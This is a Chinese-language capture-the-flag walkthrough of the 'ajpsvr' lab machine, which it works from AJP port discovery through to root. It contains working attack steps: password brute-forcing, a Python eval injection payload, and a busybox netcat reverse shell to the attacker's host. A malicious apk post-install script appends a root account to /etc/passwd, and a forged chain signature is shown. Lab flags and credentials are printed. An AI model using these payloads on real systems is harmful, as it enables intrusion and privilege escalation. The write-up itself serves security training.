---
date: 2025-11-16T12:57:36+08:00
title : 'MazeSec-ajpsvr'
categories:
  - Target Machine
tags:
  - mazesec
---

```text
$ nmap -sVC -O -p 22,80,8010 192.168.31.95 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-11-16 00:08 EST
Nmap scan report for 192.168.31.95
Host is up (0.00052s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.9 (protocol 2.0)
| ssh-hostkey:
|   256 fc:b2:88:5d:09:d8:06:40:81:cd:5a:5c:53:79:60:54 (ECDSA)
|_  256 5b:b9:4d:de:03:f0:ee:72:d3:e3:e9:9d:e8:f1:3f:bd (ED25519)
80/tcp   open  http    nginx
|_http-title: 403 Forbidden
8010/tcp open  xmpp?
| fingerprint-strings:
|   GenericLines:
|_    ajpy
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port8010-TCP:V=7.95%I=7%D=11/16%Time=69195C5B%P=x86_64-pc-linux-gnu%r(G
SF:enericLines,8,"\x124\0\x04ajpy");
MAC Address: 08:00:27:4B:96:4E (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.99 seconds

$ feroxbuster -u ' http://192.168.31.95/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt -C 404,502

403      GET       13l       81w      548c http://192.168.31.95/
[####################] - 53s   882180/882180  0s      found:1       errors:0
[####################] - 48s   882180/882180  18570/s http://192.168.31.95/
```

没扫到任何结果

搜一下 ajpy

![截图 1](assets/001.png)

![截图 2](assets/002.png)

好像是一种协议

我们通过询问 ai 的怎么利用的详细步骤

```text
shell

sudo apt update
sudo apt install -y apache2
sudo a2enmod proxy proxy_ajp headers proxy_http

sudo tee /etc/apache2/sites-available/ajp-app.conf << 'EOF'
<VirtualHost *:8000>
    ProxyPreserveHost On

    # 将 / 发往本机 8010 AJP
    ProxyPass        /app  ajp://192.168.31.95:8010/ secret= retry=0
    ProxyPassReverse /app  ajp://192.168.31.95:8010/

    # 可选补充配置（根据实际需求添加）
    ErrorLog \${APACHE_LOG_DIR}/ajp-app-error.log
    CustomLog \${APACHE_LOG_DIR}/ajp-app-access.log combined
</VirtualHost>
EOF

sudo a2ensite ajp-app.conf
sudo systemctl restart apache2


$ feroxbuster -u ' http://127.0.0.1:8000/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt -C 404,502 -q
                                                                                                                                                                                                                404      GET        1l        3w       39c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        1l        3w       15c http://127.0.0.1:8000/
200      GET        1l        3w       21c http://127.0.0.1:8000/login
200      GET        1l        2w       12c http://127.0.0.1:8000/test
200      GET        1l        2w        9c http://127.0.0.1:8000/backdoor
```

到处试试

![截图 3](assets/003.png)

![截图 4](assets/004.png)

![截图 5](assets/005.png)

![截图 6](assets/006.png)

```text
$ curl ' http://192.168.31.187:8000/login?password=admin'
```

没有回显，尝试爆破一下

![截图 7](assets/007.png)

我们筛选一下 rockyou 字典里面五个字以内的

```text
$ grep -xE '.{5}' password_dict.txt > filtered_dict.txt
```

在爆破的时候因为有特殊字符所以最后要进行 url 编码

![截图 8](assets/008.png)

![截图 9](assets/009.png)

访问 /backdoooooooooooooooooor 页面空

尝试常用参数 cmd

```text
$ curl ' http://192.168.31.187:8000/backdoooooooooooooooooor?cmd=id'
<built-in function id>
```

应该是用了 eval 啥的，可以执行 python

```text
$ curl 'http://127.0.0.1:8000/backdoooooooooooooooooor?cmd=__import__("os").popen("id").read()'
uid=1000(welcome) gid=1000(welcome) groups=1000(welcome)
```

访问 http://192.168.31.187:8000/backdoooooooooooooooooor?cmd=__import__(%27os%27).popen(%27busybox%20nc%20192.168.31.187%201234%20-e%20/bin/bash%27).read()

```text
(remote) welcome@localhost:/home/welcome$ id
uid=1000(welcome) gid=1000(welcome) groups=1000(welcome)

(remote) welcome@localhost:/home/welcome$ cat user.txt
flag{5a80870310e5a3bc10c00ef6d20a3cac}
```

sudo 需要密码，我们没有密码 sudo 用不了

```text
(remote) welcome@localhost:/home/welcome$ cat /etc/passwd
root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/mail:/sbin/nologin
news:x:9:13:news:/usr/lib/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin
cron:x:16:16:cron:/var/spool/cron:/sbin/nologin
ftp:x:21:21::/var/lib/ftp:/sbin/nologin
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
games:x:35:35:games:/usr/games:/sbin/nologin
ntp:x:123:123:NTP:/var/empty:/sbin/nologin
guest:x:405:100:guest:/dev/null:/sbin/nologin
nobody:x:65534:65534:nobody:/:/sbin/nologin
klogd:x:100:101:klogd:/dev/null:/sbin/nologin
chrony:x:101:102:chrony:/var/log/chrony:/sbin/nologin
nginx:x:102:104:nginx:/var/lib/nginx:/sbin/nologin
welcome:x:1000:1000::/home/welcome:/bin/sh
superuser:x:1001:1001::/home/superuser:/bin/sh

(remote) welcome@localhost:/home/welcome$ netstat -tunlp
netstat: showing only processes with your user ID
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:8010            0.0.0.0:*               LISTEN      2889/python3
tcp        0      0 127.0.0.1:5000          0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp        0      0 :::80                   :::*                    LISTEN      -
tcp        0      0 :::22                   :::*                    LISTEN      -
```

有一个 5000 端口

```text
(remote) welcome@localhost:/opt/server$ ps | grep 5000
 2747 root      0:00 /usr/bin/docker-proxy -proto tcp -host-ip 127.0.0.1 -host-port 5000 -container-ip 172.17.0.2 -container-port 5000
20255 welcome   0:00 grep 5000

(remote) welcome@localhost:/home$ nc 127.0.0.1 5000
Welcome to SignatureChain CTF over TCP!
Type 'view', 'submit', 'hint', or 'exit'
> view
[
  {
    "index": 1,
    "sender": "system",
    "recipient": "alice",
    "amount": 100,
    "signature": "14ed219616014b683ae66d1ec2e098c84ff09695b33fff0a7652505e260be0aa",
    "note": "1"
  },
  {
    "index": 2,
    "sender": "alice",
    "recipient": "bob",
    "amount": 50,
    "signature": "08188ce485e280ba7d8c614a776a478d75ac2e985a535d1d126117ceb59ac952",
    "note": "2"
  }
]
> hint
[Hint 1] Use 'view' to inspect part of the blockchain.
[Hint 2] The signature is just sha256(sender->recipient:amount).
[Hint 3] Try forging a valid signature with this knowledge.
[Hint 4] What if admin sent you 999 coins?
```

是一个 CTF 挑战

做了一下也没法提交，有 bug 可能？

尝试本地再找找

```text
(remote) welcome@localhost:/opt/server$ cat server.py
...
FLAG = "flag{superuser/f124cf868d5e3fa5a7de39f80a2f9a0e}"

...
if __name__ == "__main__":
    start_server()
```

本地找到了源码

有个凭证信息，我们尝试一下

```text
(remote) welcome@localhost:/$ su superuser
Password: f124cf868d5e3fa5a7de39f80a2f9a0e
(remote) superuser@localhost:/$ id
uid=1001(superuser) gid=1001(superuser) groups=300(abuild),1001(superuser)
```

成功登录了，所以可能是有点 bug 我们待会再回来试试

```text
(remote) superuser@localhost:/$ sudo -l
User superuser may run the following commands on localhost:
    (ALL) NOPASSWD: /sbin/apk

(remote) superuser@localhost:/home/superuser/malicious-pkg$ cat << 'EOF' > APKBUILD
> pkgname=pwn
> pkgver=1.0.0
> pkgrel=0
> pkgdesc="pwn"
> url="https://example.com"
> arch="noarch"
> license="GPL"
> install="pwn.post-install"
> package() {
>     mkdir -p "$pkgdir"
> }
> EOF

(remote) superuser@localhost:/home/superuser/malicious-pkg$ cat << 'EOF' > pwn.post-install
> #!/bin/bash
> echo 'hacker:$1$DhMw2ANK$s0Iu1RQPCyn8jbR7asAjl0:0:0:hack,,,:/root:/bin/bash' >> /etc/passwd
> EOF

(remote) superuser@localhost:/home/superuser/malicious-pkg$ abuild-keygen -a
>>> Generating public/private rsa key pair for abuild
Enter file in which to save the key [/home/superuser/.abuild/superuser-6919c4cf.rsa]:
writing RSA key
>>>
>>> You'll need to install /home/superuser/.abuild/superuser-6919c4cf.rsa.pub into
>>> /etc/apk/keys to be able to install packages and repositories signed with
>>> /home/superuser/.abuild/superuser-6919c4cf.rsa
>>>
>>> Please remember to make a safe backup of your private key:
>>> /home/superuser/.abuild/superuser-6919c4cf.rsa
>>>

(remote) superuser@localhost:/home/superuser/malicious-pkg$ abuild -r
>>> pwn: Building superuser/pwn 1.0.0-r0 (using abuild 3.14.1-r4) started Sun, 16 Nov 2025 20:38:43 +0800
>>> pwn: Validating /home/superuser/malicious-pkg/APKBUILD...
>>> WARNING: pwn: pwn.post-install: found chmod
             Permissions should be fixed in APKBUILD package()
>>> WARNING: pwn: No maintainer
>>> pwn: Analyzing dependencies...
>>> pwn: Installing for build: build-base
WARNING: opening /home/superuser/packages//superuser: No such file or directory
fetch http://mirrors.ustc.edu.cn/alpine/v3.21/main/x86_64/APKINDEX.tar.gz
fetch https://mirrors.tuna.tsinghua.edu.cn/alpine/v3.19/main/x86_64/APKINDEX.tar.gz
fetch https://mirrors.tuna.tsinghua.edu.cn/alpine/v3.19/community/x86_64/APKINDEX.tar.gz
(1/1) Installing .makedepends-pwn (20251116.123845)
OK: 749 MiB in 155 packages
>>> pwn: Cleaning up srcdir
>>> pwn: Cleaning up pkgdir
>>> pwn: Cleaning up tmpdir
>>> WARNING: pwn: APKBUILD does not run any tests!
    Alpine policy will soon require that packages have any relevant testsuites run during the build process.
    To fix, either define a check() function, or declare !check in $options to indicate the package does not have a testsuite.
>>> pwn: Entering fakeroot...
>>> pwn*: Running postcheck for pwn
>>> pwn*: Preparing package pwn...
>>> pwn*: Adding .post-install
>>> pwn*: Tracing dependencies...
>>> pwn*: Package size: 1.0 B
>>> pwn*: Compressing data...
>>> pwn*: Create checksum...
>>> pwn*: Create pwn-1.0.0-r0.apk
>>> pwn: Build complete at Sun, 16 Nov 2025 20:38:45 +0800 elapsed time 0h 0m 2s
>>> pwn: Cleaning up srcdir
>>> pwn: Cleaning up pkgdir
>>> pwn: Uninstalling dependencies...
(1/1) Purging .makedepends-pwn (20251116.123845)
OK: 749 MiB in 154 packages
>>> pwn: Updating the superuser/x86_64 repository index...
ERROR: pwn-1.0.0-r0.apk: UNTRUSTED signature
>>> ERROR: pwn: Failed to create index
>>> pwn: Uninstalling dependencies...
ERROR: No such package: .makedepends-pwn

(remote) superuser@localhost:/home/superuser$ sudo apk add --allow-untrusted ~/packages/superuser/x86_64/pwn-1.0.0-r0.apk
(1/1) Installing pwn (1.0.0-r0)
Executing pwn-1.0.0-r0.post-install
OK: 749 MiB in 155 packages
```

如果结果失败的话使用

```text
(remote) superuser@localhost:/home/superuser$ sudo apk del pwn
(1/1) Purging pwn (1.0.0-r0)
OK: 749 MiB in 154 packages
```

就卸载了

```text
(remote) superuser@localhost:/home/superuser$ su hacker
Password: 111111
(remote) root@localhost:/home/superuser#

(remote) root@localhost:/root# cat root.txt
flag{bd941f8fb8a7b5b1c34bd71a349d6d04}
```

最后我们看一下这个程序

构造一下答案

在 Windows 上，常见终端/客户端通常不会把 \x04 发到远端 TCP 连接，因此服务器收不到“结束信号”。

许多 Windows 客户端（如 telnet 、部分 nc/ncat ）处于行模式或会本地处理控制键， Ctrl+D 被吞掉或无效，导致循环一直等待更多数据，表现为“不能结束”。

新代码

代码

```text
import socket
import threading
import json
import hashlib

FLAG = "flag{superuser/f124cf868d5e3fa5a7de39f80a2f9a0e}"

def fake_sign(data):
    return hashlib.sha256(data.encode()).hexdigest()

blockchain = [
    {
        "index": 1,
        "sender": "system",
        "recipient": "alice",
        "amount": 100,
        "signature": fake_sign("system->alice:100"),
    },
    {
        "index": 2,
        "sender": "alice",
        "recipient": "bob",
        "amount": 50,
        "signature": fake_sign("alice->bob:50"),
    },
    {
        "index": 3,
        "sender": "admin",
        "recipient": "you",
        "amount": 999,
        "signature": fake_sign("admin->you:999"),
        "note": f"congrats! here is your flag: {FLAG}"
    }
]

hints = [
    "[Hint 1] Use 'view' to inspect part of the blockchain.",
    "[Hint 2] The signature is just sha256(sender->recipient:amount).",
    "[Hint 3] Try forging a valid signature with this knowledge.",
    "[Hint 4] What if admin sent you 999 coins?"
]

def handle_client(conn, addr):
    conn.sendall(b"Welcome to SignatureChain CTF over TCP!\nType 'view', 'submit', 'hint', or 'exit'\n> ")
    while True:
        try:
            data = conn.recv(4096)
            if not data:
                break
            cmd = data.decode().strip()

            if cmd == "exit":
                conn.sendall(b"Goodbye!\n")
                break

            elif cmd == "view":
                partial_chain = json.dumps(blockchain[:2], indent=2)
                conn.sendall(partial_chain.encode() + b"\n> ")

            elif cmd == "hint":
                for h in hints:
                    conn.sendall(h.encode() + b"\n")
                conn.sendall(b"> ")

            elif cmd == "submit":
                conn.sendall(b"Paste your JSON chain (end with EOF, Ctrl+D, or Ctrl+Z on Windows):\n")
                user_input = b""
                while True:
                    part = conn.recv(4096)
                    if not part:
                        break
                    user_input += part
                    # End conditions:
                    # - Ctrl+D sends EOT (0x04) in many terminals
                    # - Ctrl+Z (0x1A) is commonly used as EOF on Windows
                    # - Literal "EOF" on its own line
                    if b"\x04" in part or b"\x1a" in part:
                        break
                    trimmed = user_input.rstrip()
                    if trimmed.endswith(b"\nEOF") or trimmed.endswith(b"\r\nEOF") or trimmed == b"EOF":
                        break

                try:
                    # Strip EOT/EOF markers
                    user_input = user_input.replace(b"\x04", b"").replace(b"\x1a", b"")
                    lines = user_input.splitlines()
                    if lines and lines[-1].strip() == b"EOF":
                        user_input = b"\n".join(lines[:-1])
                    user_chain = json.loads(user_input.decode())
                    for block in user_chain:
                        expected = fake_sign(f"{block['sender']}->{block['recipient']}:{block['amount']}")
                        if block["signature"] != expected:
                            conn.sendall(f"Invalid signature in block {block['index']}\n> ".encode())
                            break
                    else:
                        if any("flag" in str(b.get("note", "")) for b in user_chain):
                            conn.sendall(f"Valid chain! Here is your flag: {FLAG}\n".encode())
                        else:
                            conn.sendall(b"Valid chain, but no flag block found.\n")
                    conn.sendall(b"> ")
                except Exception as e:
                    conn.sendall(f"JSON parse error: {str(e)}\n> ".encode())

            else:
                conn.sendall(b"Unknown command. Try 'view', 'hint', 'submit', or 'exit'\n> ")

        except Exception:
            break
    conn.close()

def start_server(host="0.0.0.0", port=5000):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((host, port))
    server.listen(5)
    print(f"[+] Listening on {host}:{port}")
    while True:
        client, addr = server.accept()
        threading.Thread(target=handle_client, args=(client, addr)).start()

if __name__ == "__main__":
    start_server()



> submit
Paste your JSON chain (end with EOF, Ctrl+D, or Ctrl+Z on Windows):
[
  {
    "index": 3,
    "sender": "admin",
    "recipient": "you",
    "amount": 999,
    "signature": "36aa0025380dd1f1c85b408b4739270944d09227c724cbc8fa43d2252526932d"
  }
]
EOF
Valid chain, but no flag block found.

> submit
Paste your JSON chain (end with EOF, Ctrl+D, or Ctrl+Z on Windows):
[
  {
    "index": 3,
    "sender": "admin",
    "recipient": "you",
    "amount": 999,
    "signature": "36aa0025380dd1f1c85b408b4739270944d09227c724cbc8fa43d2252526932d",
    "note": "flag here"
  }
]
EOF
Valid chain! Here is your flag: flag{superuser/f124cf868d5e3fa5a7de39f80a2f9a0e}
```

原页链接（显示文字与地址不同）

```text
http://127.0.0.1:8000/backdoooooooooooooooooor?cmd=__import__(%22os%22).popen(%22id%22).read()
```
